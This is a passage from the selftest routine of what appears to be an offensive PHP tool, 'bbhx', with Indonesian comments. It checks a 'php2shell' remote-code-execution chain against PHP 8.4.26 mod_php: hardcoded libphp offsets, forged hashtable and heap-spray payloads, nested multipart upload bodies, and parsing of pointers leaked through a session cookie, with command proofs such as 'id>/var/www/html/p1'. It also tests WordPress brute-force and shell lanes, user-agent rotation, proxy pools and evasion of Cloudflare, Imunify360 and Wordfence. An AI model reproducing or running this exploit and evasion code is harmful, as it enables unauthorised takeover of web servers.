    list($ppX, $ppXw) = p2s_pick_profile(['php_version' => '8.4.26', 'server' => ['product' => 'apache']], 'php-8.4.26-mod-php-trixie-amd64');
    $okP2sPick = $ppA !== null && $ppA['name'] === 'php-8.4.26-mod-php-trixie-amd64'
        && $ppA['off']['zif'] === 0x465370 && $ppA['off']['dtor'] === 0x65eb60 && $ppA['off']['htdata'] === 0xf8398
        && $ppA['workers'] === 150 && $ppA['main_bucket_count'] === 87
        && $ppN === null && $ppF === null && $ppX !== null && $ppX['name'] === 'php-8.4.26-mod-php-trixie-amd64'
        && p2s_hex('0x465370') === 0x465370 && p2s_hex('zz') === null;
    $okP2sPick ? ok('p2s_pick_profile: 8.4.26+apache auto -> production_modphp (offset 0x465370/0x65eb60/0xf8398, workers 150 -> 149 holder); nginx/8.4.27 ditolak')
        : bad('p2s_pick_profile: ' . json_encode([$ppA['name'] ?? null, $ppNw, $ppFw, $ppXw]));
    list($catA) = p2s_catalog_for_version('8.4.26');
    $okP2sCat = count(p2s_catalog_for_version('8.4.26')) >= 2 && count(p2s_catalog_for_version('8.4.27')) === 0
        && in_array('php-8.4.26-mod-php-trixie-amd64', p2s_profile_names(), true)
        && strlen(p2s_profiles()['php-8.4.26-mod-php-trixie-amd64']['libphp_sha256']) === 64;
    $okP2sCat ? ok('p2s catalog: 8.4.26 punya profil production + legacy; 8.4.27 kosong; profil production lengkap')
        : bad('p2s catalog: ' . json_encode([count(p2s_catalog_for_version('8.4.26')), p2s_profile_names()]));
    $p2sP = p2s_profiles()['php-8.4.26-mod-php-trixie-amd64'];
    $p2sT1 = p2s_target(new Http('http://127.0.0.1:18110'));
    $p2sT2 = p2s_target(new Http('http://x/blog'));
    $p2sT3 = p2s_target(new Http('http://x/blog/index.php'));
    ($p2sT1['path'] === '/index.php' && $p2sT1['port'] === 18110
        && $p2sT2['path'] === '/blog/index.php' && $p2sT3['path'] === '/blog/index.php')
        ? ok('p2s_target: root -> /index.php, subdir -> /blog/index.php, port kebaca')
        : bad('p2s_target: ' . json_encode([$p2sT1, $p2sT2, $p2sT3]));
    $p2sHt = p2s_build_ht(0x1000000, 0x2000000, 'id');
    $p2sU = function ($s, $o, $n) { $a = unpack($n === 8 ? 'P' : 'V', substr($s, $o, $n)); return $a[1]; };
    $p2sSpr = p2s_spray(384, 0x3000000, 1, 0x107);
    $okP2sHt = strlen($p2sHt) === 384 && strlen($p2sSpr) === 384
        && $p2sU($p2sHt, 0x00, 4) === 1 && $p2sU($p2sHt, 0x04, 4) === 7
        && $p2sU($p2sHt, 0x10, 8) === 0x1000020 && $p2sU($p2sHt, 0x30, 8) === 0x2000000
        && $p2sU($p2sHt, 0x4C, 4) === 1 && $p2sU($p2sHt, 0x70, 8) === 0x1000080
        && $p2sU($p2sHt, 0x78, 4) === 6 && $p2sU($p2sHt, 0x80, 4) === 1 && $p2sU($p2sHt, 0x84, 4) === 0x106
        && $p2sU($p2sHt, 0x90, 8) === 2 && substr($p2sHt, 0x98, 3) === "id\0"
        && $p2sU($p2sSpr, 8, 4) === 1 && $p2sU($p2sSpr, 12, 4) === 0x0A
        && $p2sU($p2sSpr, 16, 8) === 0x3000000 && $p2sU($p2sSpr, 24, 4) === 0x107
        && $p2sU($p2sSpr, 40, 4) === 1 && $p2sU($p2sSpr, 48, 8) === 0x3000000 && substr($p2sSpr, 0, 8) === 'SSSSSSSS';
    $okP2sHt ? ok('p2s_build_ht + p2s_spray: 384B, pDestructor@0x30=zif, argc@0x4C=1, arg1@0x70, zend_string@0x80, fake ref tiap 32B dari offset 8')
        : bad('p2s ht/spray: ' . bin2hex(substr($p2sHt, 0x30, 8)) . ' / ' . bin2hex(substr($p2sSpr, 8, 32)));
    $p2sFill = p2s_forge_fill(10, 2, 0xC8000, 5);
    $p2sHdr = 2 * 0x1000 - 0x1018;
    $okP2sFill = strlen($p2sFill) === 10 * 4096 - 25
        && $p2sU($p2sFill, $p2sHdr, 4) === 0 && $p2sU($p2sFill, $p2sHdr + 4, 4) === 0x16
        && $p2sU($p2sFill, $p2sHdr + 8, 8) === 0 && $p2sU($p2sFill, $p2sHdr + 0x10, 8) === 0xC8000
        && substr($p2sFill, $p2sHdr + 0x18, 8) === '/05BBBBB';
    $okP2sFill ? ok('p2s_forge_fill: G field = pages*4096-25, fake zend_string header di page*0x1000-0x1018 (len 0xC8000, tag /NNBBBBB)')
        : bad('p2s_forge_fill: ' . bin2hex(substr($p2sFill, $p2sHdr, 32)));
    $p2sA2 = p2s_a2_body($p2sP);
    $p2sB2 = p2s_b2_body($p2sP, 0x7f000e480000, 0x7f001065eb60, 'id');
    $okP2sAB = substr_count($p2sA2, '--' . P2S_BOUNDARY . "\r\n") === 2 + 115 + 880
        && has($p2sA2, "filename=\"\"\r\nContent-Type: application/octet-stream\r\n\r\n--" . P2S_BOUNDARY)
        && has($p2sA2, 'name="PHP_SESSION_UPLOAD_PROGRESS"') && has($p2sA2, str_repeat('a', 32))
        && substr_count($p2sB2, '--' . P2S_BOUNDARY . "\r\n") === 500 + 1 + 2 + 495
        && has($p2sB2, p2s_build_ht(0x7f000e480000, 0x7f001065eb60, 'id'))
        && has($p2sB2, pack('V', 1) . "\x0A\0\0\0" . pack('P', 0x7f000e480000))
        && p2s_nest_name(0, 64, 90) === 'files[R00000' . str_repeat('K', 90) . ']' . str_repeat('[a]', 62);
    $okP2sAB ? ok('p2s A2/B2 builders: 997 part nested-OOM (880 depth-64 + 115 filler), 998 part spray+ht, nest_name cocok referensi')
        : bad('p2s A2/B2: parts ' . substr_count($p2sA2, '--' . P2S_BOUNDARY . "\r\n") . '/' . substr_count($p2sB2, '--' . P2S_BOUNDARY . "\r\n"));
    // parser leak sintetis: 50x dtor (paling sering), 100 pointer id unik, 87 pointer main (delta valid), 87 decoy (delta invalid), 80 kandidat (delta < min)
    $p2sLib = 0x7f0010000000;
    $p2sDtor = 0x65eb60;
    $p2sZdtor = $p2sLib + $p2sDtor;
    $p2sMainB = $p2sLib - 0x1c00000;
    $p2sWords = [];
    for ($i = 0; $i < 50; $i++) $p2sWords[] = $p2sZdtor;
    for ($i = 0; $i < 100; $i++) $p2sWords[] = 0x7f0352200000 + $i * 0x100;
    for ($i = 0; $i < 87; $i++) $p2sWords[] = $p2sMainB + 0x1000 + $i * 0x40;
    for ($i = 0; $i < 87; $i++) $p2sWords[] = 0x7f0356000000 + 0x1000 + $i * 0x40;
    for ($i = 0; $i < 80; $i++) $p2sWords[] = ($p2sLib - 0x1800000) + 0x1000 + $i * 0x40;
    for ($i = 0; $i < 10; $i++) $p2sWords[] = 0x7f0010600000 + 0x1000 + $i * 0x40;
    $p2sPayload = '';
    foreach ($p2sWords as $w) $p2sPayload .= pack('P', $w);
    $p2sResp = "HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=" . rawurlencode($p2sPayload) . "\r\nContent-Length: 0\r\n\r\n";
    $p2sLeak = p2s_parse_leak($p2sResp, $p2sP);
    $p2sLeakBad = p2s_parse_leak("HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=abc\r\n\r\n", $p2sP);
    $p2sLeakZero = p2s_parse_leak("HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=" . rawurlencode(str_repeat("\0", 512)) . "\r\n\r\n", $p2sP);
    // kasus kernel mmap_rnd_bits=32 (WSL2): pointer di 0x79.. bukan 0x7f.. (top qword 0x79968f1cbb60 = libphp 0x79968eb6d000 + 0x65eb60)
    $p2sLib2 = 0x79968eb6d000;
    $p2sMain2 = 0x79968ce00000;
    $p2sW2 = [];
    for ($i = 0; $i < 1095; $i++) $p2sW2[] = $p2sLib2 + $p2sDtor;
    for ($i = 0; $i < 200; $i++) $p2sW2[] = 0x79968c9f2b00 + $i * 0x100;
    for ($i = 0; $i < 87; $i++) $p2sW2[] = $p2sMain2 + 0x1000 + $i * 0x40;
    for ($i = 0; $i < 79; $i++) $p2sW2[] = 0x79968c600000 + 0x1000 + $i * 0x40;
    $p2sPay2 = '';
    foreach ($p2sW2 as $w) $p2sPay2 .= pack('P', $w);
    $p2sLeakLow = p2s_parse_leak("HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=" . rawurlencode($p2sPay2) . "\r\n\r\n", $p2sP);
    $okP2sLeak = !empty($p2sLeak['ok'])
        && $p2sLeak['decoded'] === strlen($p2sPayload)
        && $p2sLeak['dtor'] === $p2sZdtor && $p2sLeak['dtor_count'] === 50
        && $p2sLeak['libphp'] === $p2sLib
        && count($p2sLeak['mains']) === 1 && $p2sLeak['mains'][0] === $p2sMainB
        && empty($p2sLeakBad['ok']) && empty($p2sLeakZero['ok'])
        && !empty($p2sLeakLow['ok']) && $p2sLeakLow['libphp'] === $p2sLib2 && $p2sLeakLow['dtor_count'] === 1095
        && count($p2sLeakLow['mains']) === 1 && $p2sLeakLow['mains'][0] === $p2sMain2;
    $okP2sLeak ? ok('p2s_parse_leak: rawurldecode cookie, modus qword = zval_ptr_dtor -> libphp, main bucket count 87 + delta lolos (decoy/short delta dibuang), cookie pendek/0 pointer ditolak, pointer 0x79.. (mmap_rnd_bits=32) ikut kebaca')
        : bad('p2s_parse_leak: ' . json_encode($p2sLeak));
    // 10k) lane wp / php2shell: parse_args + resolve + helper menu
    $ln = function ($argvs) { return bbhx_lane_resolve(parse_args(array_merge(['bbhx.php'], $argvs))); };
    $ln1 = $ln(['php2shell', '-u', 'http://x', '--probe']);
    $ln2 = $ln(['wp', '-u', 'http://x', 'stack']);
    $ln3 = $ln(['-u', 'http://x', 'php2shell']);
    $ln4 = $ln(['-u', 'http://x', 'brute', '-U', 'admin']);
    $ln5 = $ln(['php2shell', '-u', 'http://x', 'scan']);
    $ln6 = $ln(['wp', '-u', 'http://x', 'php2shell']);
    $ln7 = $ln(['php2shell', '-u', 'http://x', 'wp']);
    $ln8 = $ln(['php2shell', '-u', 'http://x']);
    $ln9 = $ln(['-u', 'http://x']);
    $ln10 = $ln(['php2shell', '-u', 'http://x', 'selftest']);
    $okLane = !empty($ln1['ok']) && $ln1['lane'] === 'php2shell' && $ln1['action'] === 'php2shell'
        && !empty($ln2['ok']) && $ln2['lane'] === 'wp' && $ln2['action'] === 'stack'
        && !empty($ln3['ok']) && $ln3['lane'] === 'php2shell' && $ln3['action'] === 'php2shell'
        && !empty($ln4['ok']) && $ln4['lane'] === 'wp' && $ln4['action'] === 'brute'
        && empty($ln5['ok']) && empty($ln6['ok']) && empty($ln7['ok'])
        && !empty($ln8['ok']) && $ln8['action'] === 'php2shell'
        && !empty($ln9['ok']) && $ln9['lane'] === 'wp' && $ln9['action'] === 'scan'
        && !empty($ln10['ok']) && $ln10['action'] === 'selftest';
    $okLane ? ok('lane wp/php2shell: token wp|php2shell, `php2shell -u URL` default action php2shell, `-u URL php2shell` kompatibel lama, campur wp+php2shell / php2shell+scan ditolak, selftest lintas lane')
        : bad('lane resolve: ' . json_encode([$ln1, $ln2, $ln5, $ln6, $ln7]));
    $pa = parse_args(['bbhx.php', 'php2shell', '-u', 'http://x', '--probe', '--workers', '1']);
    $GjB = $G['json']; $G['json'] = false;
    $bannerMenu = bbhx_banner(true);
    $G['json'] = $GjB;
    $okMenu = !empty($pa['probe']) && (int) $pa['workers'] === 1
        && bbhx_menu_proof_cmd('id', '/var/www/html/p1') === 'id>/var/www/html/p1'
        && bbhx_menu_proof_cmd('id>/x', '/var/www/html/p1') === 'id>/x'
        && bbhx_menu_proof_cmd('', '/p') === 'id>/p'
        && bbhx_menu_proof_fetch('/var/www/html/p1') === '/p1'
        && bbhx_menu_proof_fetch('/var/www/html/') === '/p1'
        && bbhx_menu_proof_fetch('-') === null
        && isset(bbhx_wp_actions()['scan']) && isset(bbhx_wp_actions()['auto'])
        && !isset(bbhx_wp_actions()['php2shell']) && !isset(bbhx_wp_actions()['selftest'])
        && isset(bbhx_lane_info()['wp']) && isset(bbhx_lane_info()['php2shell'])
        && has($bannerMenu, 'P H P 2 S H E L L') && has($bannerMenu, 'W O R D P R E S S');
    $okMenu ? ok('menu helper: proof cmd (id + path -> id>path, redirect lama tidak ditimpa), fetch default (/p1), peta action WP tanpa php2shell/selftest, lane info, banner WP / PHP2SHELL')
        : bad('menu helper: ' . json_encode([$pa, bbhx_menu_proof_cmd('id', '/p'), bbhx_menu_proof_fetch('/var/www/html/p1')]));
    // 10l) stealth/proxy: opsi CLI -> cfg Http, validasi proxy, jeda delay+jitter+rate, rotasi UA, header browser
    $Ghttp = $G['http'] ?? null;
    $ps = parse_args(['bbhx.php', 'wp', '-u', 'http://x', '--stealth', '--proxy', '127.0.0.1:8080', '--rate', '5']);
    $sc = bbhx_stealth_cfg($ps);
    $ps2 = parse_args(['bbhx.php', '-u', 'http://x', '--delay', '0', '--jitter', '10', '--proxy', 'socks5://127.0.0.1:1080']);
    $sc2 = bbhx_stealth_cfg($ps2);
    $G['http'] = $sc;
    $hs = new Http('http://x');
    $G['http'] = $Ghttp;
    $okStealth = $sc['proxy'] === 'http://127.0.0.1:8080' && $sc['delay_ms'] === 60 && $sc['jitter_ms'] === 300
        && $sc['rotate_ua'] === true && $sc['headers'] === true && $sc['rate'] === 5
        && $sc2['proxy'] === 'socks5://127.0.0.1:1080' && $sc2['delay_ms'] === 0 && $sc2['jitter_ms'] === 10 && $sc2['rotate_ua'] === false
        && bbhx_proxy_norm('') === null && bbhx_proxy_norm('ftp://127.0.0.1:21') === null && bbhx_proxy_norm('127.0.0.1') === null
        && bbhx_proxy_norm('http://127.0.0.1:8080') === 'http://127.0.0.1:8080'
        && bbhx_stealth_mask_proxy('http://user:secret@127.0.0.1:8080') === 'http://user:***@127.0.0.1:8080'
        && bbhx_stealth_wait_ms(['delay_ms' => 100, 'jitter_ms' => 50, 'rate' => 0], 0.5) === 125
        && bbhx_stealth_wait_ms(['delay_ms' => 100, 'jitter_ms' => 0, 'rate' => 2], 0.0, 10) === 490
        && count(bbhx_ua_pool()) >= 5 && has(implode("\n", bbhx_stealth_headers()), 'Accept-Language')
        && $hs->proxy === 'http://127.0.0.1:8080' && $hs->delay_ms === 60 && $hs->jitter_ms === 300 && $hs->rate === 5
        && $hs->rotate_ua === true && count($hs->extra_headers) >= 2 && in_array($hs->pick_ua(), bbhx_ua_pool(), true)
        && has(bbhx_http_summary($sc), 'proxy http://127.0.0.1:8080') && has(bbhx_http_summary($sc), 'rotate-ua');
    $okStealth ? ok('stealth/proxy: --stealth -> delay 60 + jitter 300 + rotate-ua + header browser, override --delay/--jitter/--rate, proxy http/socks5 + validasi + mask password, jeda delay+jitter+rate (490ms), Http pakai proxy/UA pool')
        : bad('stealth/proxy: ' . json_encode([$sc, $sc2, $hs->proxy ?? null, bbhx_stealth_wait_ms(['delay_ms' => 100, 'jitter_ms' => 0, 'rate' => 2], 0.0, 10)]));
    // 10m) JSON seragam: field wajib semua action, ok/error dari data + exit awal, blok http
    $keep = [$G['data'] ?? null, $G['json_ctx'] ?? null, $G['last_bad'] ?? null, $G['http'] ?? null, $G['t_start'] ?? null, $G['http_last_error'] ?? null];
    $G['http'] = $sc;
    $G['t_start'] = microtime(true) - 0.05;
    $G['last_bad'] = null;
    $G['json_ctx'] = ['action' => 'php2shell', 'lane' => 'php2shell', 'target' => 'http://127.0.0.1:18110', 'error' => null, 'fail' => false];
    $G['data'] = ['tool' => ['name' => 'bbhx', 'version' => BBHX_VERSION], 'target' => 'http://127.0.0.1:18110', 'php2shell' => ['ok' => true, 'stage' => 'proof']];
    $jA = bbhx_json_finalize();
    $G['json_ctx'] = ['action' => 'panel', 'lane' => 'wp', 'target' => 'http://x', 'error' => null, 'fail' => false];
    $G['data'] = ['tool' => ['name' => 'bbhx', 'version' => BBHX_VERSION], 'target' => 'http://x', 'panel' => null];
    $G['last_bad'] = 'shell belum dapat (kasih -U/-P atau plugin vulnerable)';
    $jB = bbhx_json_finalize();
    $G['json_ctx'] = ['action' => 'brute', 'lane' => 'wp', 'target' => 'http://x', 'error' => null, 'fail' => false];
    $G['data'] = ['target' => 'http://x', 'brute_hits' => []];
    $G['last_bad'] = 'tidak ada kombinasi yang cocok';
    $jC = bbhx_json_finalize();
    $G['json_ctx'] = ['action' => 'cmd', 'lane' => 'wp', 'target' => 'http://x', 'error' => null, 'fail' => false];
    $G['data'] = ['target' => 'http://x'];
    bbhx_json_fail('fatal: boom');
    $jD = bbhx_json_finalize();
    $G['json_ctx'] = ['action' => 'auto', 'lane' => 'wp', 'target' => 'http://x', 'error' => null, 'fail' => false];
    $G['data'] = ['target' => 'http://x', 'auto' => ['stages' => [], 'shell' => ['url' => 'http://x/s.php'], 'ics_inject' => null]];
    $G['last_bad'] = null;
    $jE = bbhx_json_finalize();
    $G['json_ctx'] = ['action' => 'stack', 'lane' => 'wp', 'target' => 'http://x', 'error' => null, 'fail' => false];
    $G['data'] = ['target' => 'http://x', 'home_code' => 0, 'stack' => ['server' => null, 'wp' => null, 'hits' => []]];
    $G['http_last_error'] = 'Failed to connect to 127.0.0.1 port 18097';
    $jF = bbhx_json_finalize();
    $G['http_last_error'] = null;
    $G['data'] = $keep[0]; $G['json_ctx'] = $keep[1]; $G['last_bad'] = $keep[2]; $G['http'] = $keep[3]; $G['t_start'] = $keep[4]; $G['http_last_error'] = $keep[5];
    $jKeys = ['tool', 'ok', 'action', 'lane', 'target', 'error', 'elapsed_ms', 'http'];
    $jHas = function ($j) use ($jKeys) { foreach ($jKeys as $k) if (!array_key_exists($k, $j)) return false; return true; };
    $okJson = $jHas($jA) && $jA['ok'] === true && $jA['action'] === 'php2shell' && $jA['lane'] === 'php2shell' && $jA['target'] === 'http://127.0.0.1:18110'
        && $jA['error'] === null && $jA['php2shell']['stage'] === 'proof' && $jA['http']['proxy'] === 'http://127.0.0.1:8080'
        && $jA['http']['rotate_ua'] === true && $jA['elapsed_ms'] >= 40 && $jA['tool']['name'] === 'bbhx'
        && $jHas($jB) && $jB['ok'] === false && $jB['action'] === 'panel' && $jB['error'] === 'shell belum dapat (kasih -U/-P atau plugin vulnerable)'
        && $jHas($jC) && $jC['ok'] === false && $jC['action'] === 'brute'
        && $jHas($jD) && $jD['ok'] === false && $jD['error'] === 'fatal: boom' && $jD['action'] === 'cmd'
        && $jHas($jE) && $jE['ok'] === true && $jE['auto']['shell']['url'] === 'http://x/s.php'
        && $jHas($jF) && $jF['ok'] === false && $jF['action'] === 'stack' && $jF['error'] === 'target tidak bisa dihubungi: Failed to connect to 127.0.0.1 port 18097'
        && bbhx_json_action_key('scan') === null && bbhx_json_action_key('php2shell') === 'php2shell'
        && bbhx_json_action_key('exploit') === 'auto' && bbhx_json_action_key('selftest') === 'selftest';
    $okJson ? ok('json seragam: field tool/ok/action/lane/target/error/elapsed_ms/http di semua dokumen, php2shell ok=true, panel gagal (exit awal) ok=false + error, brute 0 hit ok=false, fail() -> ok=false, auto shell ok=true, stack target mati (home_code 0) ok=false + error, blok http (proxy/stealth)')
        : bad('json seragam: ' . json_encode([$jA, $jB, $jC, $jD, $jE, $jF]));
    // 10n) proxy pool + WAF adaptive: baca file pool, dedupe, deteksi WAF (CF/Imunify/WF/429), rotasi/cooldown proxy, backoff, statistik
    $poolFile = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_pool_' . getmypid() . '.txt';
    @file_put_contents($poolFile, "# pool\n127.0.0.1:8080\nsocks5://127.0.0.1:1080\n127.0.0.1:8080\nbad-proxy\n\nhttp://127.0.0.1:8081\n");
    $pr = bbhx_proxy_pool_read($poolFile);
    $psPool = parse_args(['bbhx.php', 'wp', '-u', 'http://x', '--proxy', '@' . $poolFile, '--proxies', $poolFile,
        '--waf-retries', '3', '--waf-backoff', '100', '--proxy-cooldown', '30']);
    $scP = bbhx_stealth_cfg($psPool);
    $prMiss = bbhx_proxy_pool_read($poolFile . '.nope');
    $pBad = bbhx_proxy_validate_opts(parse_args(['bbhx.php', '-u', 'http://x', '--proxy', 'ftp://bad:21']));
    $pMiss = bbhx_proxy_validate_opts(parse_args(['bbhx.php', '-u', 'http://x', '--proxies', $poolFile . '.nope']));
    @unlink($poolFile);
    $cf = bbhx_waf_detect(403, ['Server' => 'cloudflare', 'CF-RAY' => '8a1-SIN', 'cf-mitigated' => 'challenge'], '<title>Just a moment...</title>');
    $cf2 = bbhx_waf_detect(403, ['cf-ray' => 'x'], '<html>Just a moment...</html>');
    $cf3 = bbhx_waf_detect(200, ['cf-ray' => 'x'], '<html>ok</html>');
    $rl = bbhx_waf_detect(429, ['Retry-After' => '7'], 'slow down');
    $im = bbhx_waf_detect(403, [], '<h1>Blocked by Imunify360</h1>');
    $wf = bbhx_waf_detect(503, [], 'blocked by Wordfence');
    $plain = bbhx_waf_detect(403, [], '<h1>Forbidden</h1>');
    $Ghttp = $G['http'] ?? null;
    $Gstat = $G['http_stats'] ?? null;
    $G['http_stats'] = null;
    $G['http'] = $scP;
    $hp = new Http('http://x');
    $G['http'] = $Ghttp;
    $pick0 = $hp->pick_proxy();
    $hp->proxy_cdown_until[$pick0] = microtime(true) + 60;
    $pick1 = $hp->pick_proxy();
    $hp->proxy_idx = 0;
    $pick1b = $hp->pick_proxy();
    $hp->proxy_cdown_until[$pick1] = 0;
    $rm = new ReflectionMethod('Http', 'waf_wait_ms');
    $rm->setAccessible(true);
    $w1 = $rm->invoke($hp, 1, []);
    $w2 = $rm->invoke($hp, 2, ['retry_after' => 7]);
    $w3 = $rm->invoke($hp, 3, ['retry_after' => 2]);
    bbhx_http_stats_add(['requests' => 2, 'retries' => 1, 'waf_kinds' => ['cloudflare'],
        'proxies' => ['127.0.0.1:8080' => ['ok' => 1, 'waf' => 1, 'conn_fail' => 0]]]);
    $hj = bbhx_http_json($scP);
    $stAfter = $G['http_stats'];
    $G['http'] = $Ghttp;
    $G['http_stats'] = $Gstat;
    $okPool = count($pr['proxies']) === 3 && count($pr['bad']) === 1 && $pr['error'] === null && $prMiss['error'] !== null
        && $scP['proxies'] === ['http://127.0.0.1:8080', 'socks5://127.0.0.1:1080', 'http://127.0.0.1:8081']
        && $scP['proxy'] === 'http://127.0.0.1:8080' && $scP['proxy_bad'] === 1
        && $scP['waf_retries'] === 3 && $scP['waf_backoff_ms'] === 100 && $scP['proxy_cooldown'] === 30
        && $pBad === 'ftp://bad:21' && $pMiss !== null && bbhx_proxy_validate_opts(parse_args(['bbhx.php', '-u', 'http://x', '--proxy', ''])) === null
        && $cf !== null && $cf['kind'] === 'cloudflare' && has($cf['reason'], 'cf-mitigated') && $cf['retry_after'] === null
        && $cf2 !== null && $cf2['kind'] === 'cloudflare' && $cf3 === null
        && $rl !== null && $rl['kind'] === 'ratelimit' && $rl['retry_after'] === 7
        && $im !== null && $im['kind'] === 'imunify' && $wf !== null && $wf['kind'] === 'wordfence' && $plain === null
        && count($hp->proxies) === 3 && $pick0 === 'http://127.0.0.1:8080' && $pick1 === 'socks5://127.0.0.1:1080' && $pick1b === 'socks5://127.0.0.1:1080'
        && $w1 >= 100 && $w1 <= 150 && $w2 >= 5000 && $w2 <= 5050 && $w3 >= 2000 && $w3 <= 2050
        && ($stAfter['requests'] ?? 0) === 2 && ($stAfter['retries'] ?? 0) === 1 && ($stAfter['waf_events'] ?? 0) === 1
        && ($stAfter['waf_kinds']['cloudflare'] ?? 0) === 1 && ($stAfter['proxies']['127.0.0.1:8080']['waf'] ?? 0) === 1
        && $hj['proxy_pool'] === 3 && count($hj['proxies']) === 3 && $hj['waf']['events'] === 1
        && ($hj['waf']['kinds']['cloudflare'] ?? 0) === 1 && $hj['waf']['retries'] === 1 && $hj['waf']['requests'] === 2
        && ($hj['waf']['proxies']['127.0.0.1:8080']['waf'] ?? 0) === 1
        && has(bbhx_http_summary($scP), 'proxy-pool 3') && has(bbhx_http_summary($scP), 'waf-retries 3');
    $okPool ? ok('proxy pool + WAF adaptive: --proxies/@file dedupe + bad dihitung, validasi, deteksi cloudflare/imunify/wordfence/429 + Retry-After, rotasi+cooldown proxy, backoff eksponensial, statistik http.waf')
        : bad('proxy pool + WAF: ' . json_encode([$pr, $scP, $cf, $rl, $im, $wf, $pick0, $pick1, $w1, $w2, $w3, $stAfter, $hj]));
    // 11) timing -> nama file (uniqid 13 hex)
    $us = 1798533032530000;
    $hex = pe_us_hex($us);
    (preg_match('/^[0-9a-f]{13}$/', $hex) && pe_hex_us($hex) === $us) ? ok('pe_us_hex/pe_hex_us OK (' . $hex . ')') : bad('timing <-> hex: ' . $hex);
    $G['selftest_active'] = false;
    $stTotal = count($G['selftest']['checks']);
    $stFailed = 0;
    foreach ($G['selftest']['checks'] as $c) if (empty($c['ok'])) $stFailed++;
    record('selftest', ['ok' => $stFailed === 0, 'total' => $stTotal, 'failed' => $stFailed, 'checks' => $G['selftest']['checks']]);
    head('SELFTEST SELESAI');
}


